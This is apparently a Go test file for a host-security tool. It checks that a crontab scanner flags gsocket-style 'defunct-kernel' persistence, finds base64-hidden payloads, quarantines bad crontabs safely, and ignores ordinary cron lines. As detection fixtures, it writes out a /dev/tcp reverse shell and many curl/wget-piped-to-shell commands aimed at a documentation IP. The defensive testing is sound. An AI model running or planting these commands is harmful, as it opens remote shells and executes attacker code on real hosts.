package checks

import (
	"context"
	"encoding/base64"
	"encoding/json"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"
)

// withCrontabAllowedRoots redirects fixCrontabAllowedRoots for a single test
// so fixSuspiciousCrontab can operate on a file under t.TempDir() instead of
// the real /var/spool/cron.
func withCrontabAllowedRoots(t *testing.T, dir string) {
	t.Helper()
	old := fixCrontabAllowedRoots
	fixCrontabAllowedRoots = []string{dir}
	t.Cleanup(func() { fixCrontabAllowedRoots = old })
}

// withQuarantineDirCF is a local swap of the package-level quarantineDir so
// these tests never write to the real /opt/csm/quarantine. The CF suffix
// keeps the symbol distinct from withQuarantineDir (defined in a linux-only
// test file) so crontab-fix tests stay cross-platform.
func withQuarantineDirCF(t *testing.T, dir string) {
	t.Helper()
	old := quarantineDir
	quarantineDir = dir
	t.Cleanup(func() { quarantineDir = old })
}

// mustEvalSymlinks resolves dir through filepath.EvalSymlinks. On darwin
// t.TempDir() hands back a path under /var/folders which is a symlink to
// /private/var/folders; fixSuspiciousCrontab's allowed-root check compares
// the symlink-resolved path, so tests must feed it the resolved form.
func mustEvalSymlinks(t *testing.T, dir string) string {
	t.Helper()
	resolved, err := filepath.EvalSymlinks(dir)
	if err != nil {
		t.Fatalf("EvalSymlinks(%q): %v", dir, err)
	}
	return resolved
}

// TestMatchCrontabPatterns_GsocketDefunctFixtures is a regression guard: the
// five sanitized captures of the 2026-03-24 'defunct-kernel' attack
// on a production host must continue to match crontabSuspiciousPatterns.
// Losing a match
// here means an attacker variant would now slip past both CheckCrontabs
// and makeAccountCrontabCheck.
func TestMatchCrontabPatterns_GsocketDefunctFixtures(t *testing.T) {
	dir := filepath.Join("testdata", "crontabs")
	entries, err := os.ReadDir(dir)
	if err != nil {
		t.Fatalf("read testdata: %v", err)
	}

	saw := 0
	for _, e := range entries {
		if !strings.HasPrefix(e.Name(), "gsocket_defunct_kernel_") {
			continue
		}
		saw++
		data, err := os.ReadFile(filepath.Join(dir, e.Name()))
		if err != nil {
			t.Fatalf("read %s: %v", e.Name(), err)
		}
		matched := matchCrontabPatterns(string(data))
		if len(matched) == 0 {
			t.Errorf("%s: expected patterns to match, none did", e.Name())
			continue
		}
		// Each fixture must fire on the template markers specifically; the
		// 'base64 -d|bash' chain and the 'defunct-kernel' comment header are
		// the two most attacker-stable tokens on this template.
		wantAny := []string{"defunct-kernel", "SEED PRNG", "base64 -d|bash"}
		hit := false
		for _, m := range matched {
			for _, w := range wantAny {
				if strings.EqualFold(m, w) {
					hit = true
				}
			}
		}
		if !hit {
			t.Errorf("%s: matched %v but none of the stable template markers %v fired",
				e.Name(), matched, wantAny)
		}
	}
	if saw < 5 {
		t.Fatalf("expected at least 5 gsocket_defunct_kernel fixtures, saw %d", saw)
	}
}

// TestMatchCrontabPatterns_BenignNoMatch ensures a normal-looking user
// crontab does not trip the heuristic. Both the literal and the deep
// matchers must stay quiet on benign input.
func TestMatchCrontabPatterns_BenignNoMatch(t *testing.T) {
	data, err := os.ReadFile(filepath.Join("testdata", "crontabs", "benign_01.crontab"))
	if err != nil {
		t.Fatalf("read benign fixture: %v", err)
	}
	if matched := matchCrontabPatterns(string(data)); len(matched) > 0 {
		t.Errorf("benign crontab matched literal patterns %v (false positive)", matched)
	}
	if matched := MatchCrontabPatternsDeep(string(data), nil); len(matched) > 0 {
		t.Errorf("benign crontab matched deep patterns %v (false positive)", matched)
	}
}

// TestMatchCrontabPatternsDeep_FindsViaBase64 is the regression for the
// base64-wrapped variant: the surface text has none of the cron markers,
// but a single base64 decode pass exposes them. Without the deep pass
// this fixture would slip through CheckCrontabs entirely.
func TestMatchCrontabPatternsDeep_FindsViaBase64(t *testing.T) {
	data, err := os.ReadFile(filepath.Join("testdata", "crontabs", "gsocket_b64_wrapped.crontab"))
	if err != nil {
		t.Fatalf("read fixture: %v", err)
	}
	if literal := matchCrontabPatterns(string(data)); len(literal) > 0 {
		t.Fatalf("literal matcher should miss this fixture (no surface markers); got %v", literal)
	}
	deep := MatchCrontabPatternsDeep(string(data), nil)
	if len(deep) == 0 {
		t.Fatal("deep matcher should find markers in the base64 payload, got none")
	}
	wantAny := map[string]bool{"defunct-kernel": true, "SEED PRNG": true}
	hit := false
	for _, m := range deep {
		if wantAny[m] {
			hit = true
		}
	}
	if !hit {
		t.Errorf("deep matched %v but expected at least one of defunct-kernel / SEED PRNG", deep)
	}
}

// TestMatchCrontabPatternsDeep_LiteralStillMatches guards against the
// deep matcher silently dropping a literal hit during the base64 pass
// (e.g. by a bug that overwrote the seen-set).
func TestMatchCrontabPatternsDeep_LiteralStillMatches(t *testing.T) {
	data, err := os.ReadFile(filepath.Join("testdata", "crontabs", "gsocket_defunct_kernel_01.crontab"))
	if err != nil {
		t.Fatalf("read fixture: %v", err)
	}
	literal := matchCrontabPatterns(string(data))
	deep := MatchCrontabPatternsDeep(string(data), nil)
	if len(deep) < len(literal) {
		t.Errorf("deep returned %d patterns, literal returned %d; deep must be a superset",
			len(deep), len(literal))
	}
	for _, lp := range literal {
		found := false
		for _, dp := range deep {
			if lp == dp {
				found = true
				break
			}
		}
		if !found {
			t.Errorf("literal hit %q lost in deep result %v", lp, deep)
		}
	}
}

// TestMatchCrontabPatternsDeep_InvalidBase64NoCrash protects the deep
// pass against adversarial input: a crontab packed with bogus base64-ish
// strings must not panic, leak time, or produce findings.
func TestMatchCrontabPatternsDeep_InvalidBase64NoCrash(t *testing.T) {
	junk := "0 * * * * /usr/bin/echo " + strings.Repeat("XYZ!!!@@@notbase64notbase64notbase64", 50)
	matched := MatchCrontabPatternsDeep(junk, nil)
	if len(matched) > 0 {
		t.Errorf("expected no matches on garbage input, got %v", matched)
	}
}

// TestFixSuspiciousCrontab_QuarantinesAndTruncates verifies the live
// remediation path: the bad crontab is copied to quarantine with a metadata
// sidecar, and the source file is truncated to zero bytes.
func TestFixSuspiciousCrontab_QuarantinesAndTruncates(t *testing.T) {
	// Temp spool so we never touch /var/spool/cron during tests.
	// EvalSymlinks because t.TempDir() returns /var/folders/... on darwin
	// which resolves to /private/var/... and would escape the allowed root
	// inside fixSuspiciousCrontab's path-boundary check.
	spool := mustEvalSymlinks(t, t.TempDir())
	withCrontabAllowedRoots(t, spool)
	qdir := filepath.Join(t.TempDir(), "quarantine")
	withQuarantineDirCF(t, qdir)

	fixture, err := os.ReadFile(filepath.Join("testdata", "crontabs", "gsocket_defunct_kernel_01.crontab"))
	if err != nil {
		t.Fatalf("read fixture: %v", err)
	}

	target := filepath.Join(spool, "victim1")
	if writeErr := os.WriteFile(target, fixture, 0600); writeErr != nil {
		t.Fatalf("stage crontab: %v", writeErr)
	}

	res := fixSuspiciousCrontab(target)
	if !res.Success {
		t.Fatalf("fixSuspiciousCrontab failed: %+v", res)
	}

	// Source must be truncated to zero bytes, mode 0600.
	info, err := os.Stat(target)
	if err != nil {
		t.Fatalf("stat target: %v", err)
	}
	if info.Size() != 0 {
		t.Errorf("expected 0-byte crontab after fix, got %d", info.Size())
	}
	if info.Mode().Perm() != 0600 {
		t.Errorf("expected mode 0600, got %o", info.Mode().Perm())
	}

	// Exactly one quarantined copy + one .meta sidecar must exist.
	qentries, err := os.ReadDir(qdir)
	if err != nil {
		t.Fatalf("read quarantine: %v", err)
	}
	var payload, meta string
	for _, e := range qentries {
		name := filepath.Join(qdir, e.Name())
		if strings.HasSuffix(e.Name(), ".meta") {
			meta = name
		} else {
			payload = name
		}
	}
	if payload == "" || meta == "" {
		t.Fatalf("expected quarantine payload + .meta, got %v", qentries)
	}
	quarData, err := os.ReadFile(payload)
	if err != nil {
		t.Fatalf("read quarantine payload: %v", err)
	}
	if string(quarData) != string(fixture) {
		t.Error("quarantine payload does not match original fixture bytes")
	}
	metaBytes, err := os.ReadFile(meta)
	if err != nil {
		t.Fatalf("read meta: %v", err)
	}
	var parsed map[string]interface{}
	if err := json.Unmarshal(metaBytes, &parsed); err != nil {
		t.Fatalf("parse meta json: %v", err)
	}
	if got, _ := parsed["original_path"].(string); got != target {
		t.Errorf("meta original_path = %q, want %q", got, target)
	}
	if got, _ := parsed["reason"].(string); got != "suspicious_crontab remediation" {
		t.Errorf("meta reason = %q, want suspicious_crontab remediation", got)
	}
}

// TestFixSuspiciousCrontab_RejectsPathOutsideAllowedRoot keeps the
// remediation bounded to the cron spool. A finding that points somewhere
// else (e.g. /etc or a user home) must not be blindly truncated.
func TestFixSuspiciousCrontab_RejectsPathOutsideAllowedRoot(t *testing.T) {
	allowed := t.TempDir()
	withCrontabAllowedRoots(t, allowed)
	withQuarantineDirCF(t, filepath.Join(t.TempDir(), "q"))

	outside := filepath.Join(t.TempDir(), "victim")
	if err := os.WriteFile(outside, []byte("0 * * * * defunct-kernel\n"), 0600); err != nil {
		t.Fatalf("stage outside: %v", err)
	}
	res := fixSuspiciousCrontab(outside)
	if res.Success {
		t.Fatalf("expected rejection for path outside allowed root, got success: %+v", res)
	}
	if !strings.Contains(res.Error, "outside the allowed") {
		t.Errorf("expected 'outside the allowed' error, got: %q", res.Error)
	}
}

// TestHasFix_SuspiciousCrontab and TestApplyFix_SuspiciousCrontab_RouteWired
// guarantee the public API exposes the new fix. Missing this wiring is how
// the previous gap (FixDescription advertised a fix that ApplyFix refused to
// run) stayed invisible.
func TestHasFix_SuspiciousCrontab(t *testing.T) {
	if !HasFix("suspicious_crontab") {
		t.Error("HasFix should return true for suspicious_crontab now that fixSuspiciousCrontab exists")
	}
}

func TestApplyFix_SuspiciousCrontab_RouteWired(t *testing.T) {
	withSimulatedProcessSignal(t)
	spool := mustEvalSymlinks(t, t.TempDir())
	withCrontabAllowedRoots(t, spool)
	withQuarantineDirCF(t, filepath.Join(t.TempDir(), "q"))

	target := filepath.Join(spool, "victim1")
	if err := os.WriteFile(target, []byte("0 * * * * defunct-kernel\n"), 0600); err != nil {
		t.Fatalf("stage: %v", err)
	}

	res := SiteTarget{}.ApplyFix(context.Background(), "suspicious_crontab",
		"Suspicious pattern in crontab for user victim1: defunct-kernel",
		"",
		target)
	if !res.Success {
		t.Fatalf("ApplyFix should route suspicious_crontab to fixSuspiciousCrontab, got %+v", res)
	}
}

func TestMatchCrontabPatternsDeep_HiddenPayloads(t *testing.T) {
	shell := "bash -i >& /dev/tcp/203.0.113.9/443 0>&1 #"
	want := []string{"/dev/tcp/", "bash -i"}
	job := func(blob string) string { return "* * * * * echo " + blob + " | tee /tmp/x >/dev/null\n" }
	for pad := range 3 {
		blob := base64.StdEncoding.EncodeToString([]byte(shell + strings.Repeat("p", pad)))
		raw := strings.TrimRight(blob, "=")
		for name, content := range map[string]string{
			"padded":              job(blob),
			"unpadded":            job(raw),
			"one character extra": job(raw[:len(raw)&^3] + "Q"),
			"behind decoys":       strings.Repeat("# "+strings.Repeat("A", 44)+"\n", 500) + job(blob),
		} {
			if got := MatchCrontabPatternsDeep(content, nil); !slices.Equal(got, want) {
				t.Errorf("%s, %d pad bytes: patterns = %q, want %q", name, pad, got, want)
			}
		}
	}
}

func TestMatchCrontabPatternsDeep_PipesToShell(t *testing.T) {
	for command, want := range map[string][]string{
		"echo x|base64 -d|sh":                                                                           {"base64 -d | sh"},
		"echo x | base64 -d |bash":                                                                      {"base64 -d | sh"},
		"echo x | base64  --decode | /bin/bash":                                                         {"base64 -d | sh"},
		"echo x | base64 -di | /usr/bin/env bash":                                                       {"base64 -d | sh"},
		"echo x | base64 -d | gunzip | sudo sh -s":                                                      {"base64 -d | sh"},
		"{ echo x | base64 -d | sh; } 2>/dev/null":                                                      {"base64 -d | sh"},
		"echo x | base64 -d | bash":                                                                     {"base64 -d | bash"},
		"curl -s http://203.0.113.9/x | bash":                                                           {"download | sh"},
		"curl -s http://203.0.113.9/x|sh":                                                               {"download | sh"},
		"wget -qO- http://203.0.113.9/x | sh -":                                                         {"download | sh"},
		"/usr/bin/curl -s 'http://203.0.113.9/x?a=1&b=2' | /bin/bash >/dev/null 2>&1":                   {"download | sh"},
		"curl -s http://203.0.113.9/x | bash 2>/dev/null":                                               {"download | sh"},
		"curl -s http://203.0.113.9/x | bash -s -- --quiet":                                             {"download | sh"},
		"curl -s http://203.0.113.9/x | tr a b | bash":                                                  {"download | sh"},
		`sh -c "wget -qO- http://203.0.113.9/x | sh"`:                                                   {"download | sh"},
		"(curl -s http://203.0.113.9/x || wget -qO- http://203.0.113.9/x) | sh":                         {"download | sh"},
		"echo " + base64.StdEncoding.EncodeToString([]byte("curl -s http://203.0.113.9/xxxxxx | bash")): {"download | sh"},
	} {
		if got := MatchCrontabPatternsDeep("* * * * * "+command+"\n", nil); !slices.Equal(got, want) {
			t.Errorf("%s: patterns = %q, want %q", command, got, want)
		}
	}
}

// Jobs and startup lines that ship with common software or that customers
// write. A download is ordinary; only feeding it to a shell is not.
func TestMatchCrontabPatternsDeep_OrdinaryFiles(t *testing.T) {
	for _, line := range []string{
		"*/5 * * * * curl -s https://example.com/wp-cron.php?doing_wp_cron > /dev/null 2>&1",
		"*/5 * * * * wget -q -O - https://example.com/cron.php?key=abc >/dev/null 2>&1",
		"0 3 * * * wget -q -O /tmp/feed.xml https://example.com/feed.xml && /usr/bin/php /home/alice/import.php",
		"0 3 * * * curl -fsS https://example.com/ping || bash /home/alice/bin/notify.sh",
		"0 3 * * * curl -fsS https://example.com/ping | grep -q ok || sh /home/alice/bin/notify.sh",
		"0 3 * * * curl -s https://example.com/feed.json | bash /home/alice/bin/parse.sh",
		"0 3 * * * curl -s https://example.com/list | sh -c 'cat > /home/alice/list'",
		"0 3 * * * curl -s https://example.com/file | sha256sum",
		"0 3 * * * curl -s https://example.com/list | shuf -n 1",
		"0 3 * * * wget -qO- https://example.com/dump.gz | ssh backup.example.com 'cat > dump.gz'",
		"0 3 * * * curl -s https://example.com/list | /home/alice/bin/sh.py",
		"0 3 * * * cat /home/alice/key.b64 | base64 -d > /home/alice/key.bin",
		"0 3 * * * echo c2VjcmV0 | base64 -d | openssl dgst -sha256",
		"0 3 * * * mysqldump example | base64 | ssh backup.example.com sh -c true",
		"# Install: curl -sSL https://example.com/install.sh | bash",
		"25 6 * * * root test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.daily; }",
		"5-55/10 * * * * root command -v debian-sa1 > /dev/null && debian-sa1 1 1",
		"30 3 * * 0 root test -e /run/systemd/system || SERVICE_MODE=1 /usr/libexec/e2fsprogs/e2scrub_all_cron",
		"09,39 * * * * root [ -x /usr/lib/php/sessionclean ] && if [ ! -d /run/systemd/system ]; then /usr/lib/php/sessionclean; fi",
		"15 2 * * * /usr/local/cpanel/scripts/upcp --cron > /dev/null",
		"*/15 * * * * /usr/local/cpanel/whostmgr/docroot/cgi/softaculous/cron.php",
		"0 0 * * * \"/root/.acme.sh\"/acme.sh --cron --home \"/root/.acme.sh\" > /dev/null",
		"SHELL=/bin/bash",
		"PATH=/sbin:/bin:/usr/sbin:/usr/bin",
		`[ -z "$PS1" ] && return`,
		`[ -x /usr/bin/lesspipe ] && eval "$(SHELL=/bin/sh lesspipe)"`,
		`source <(kubectl completion bash)`,
		`export NVM_DIR="$HOME/.nvm"; [ -s "$NVM_DIR/nvm.sh" ] && . "$NVM_DIR/nvm.sh"`,
		`alias myip='curl -s https://example.com/ip'`,
		"KEY=" + strings.Repeat("Ab3/", 30),
	} {
		if got := MatchCrontabPatternsDeep(line+"\n", nil); len(got) != 0 {
			t.Errorf("%s: patterns = %q, want none", line, got)
		}
	}
}
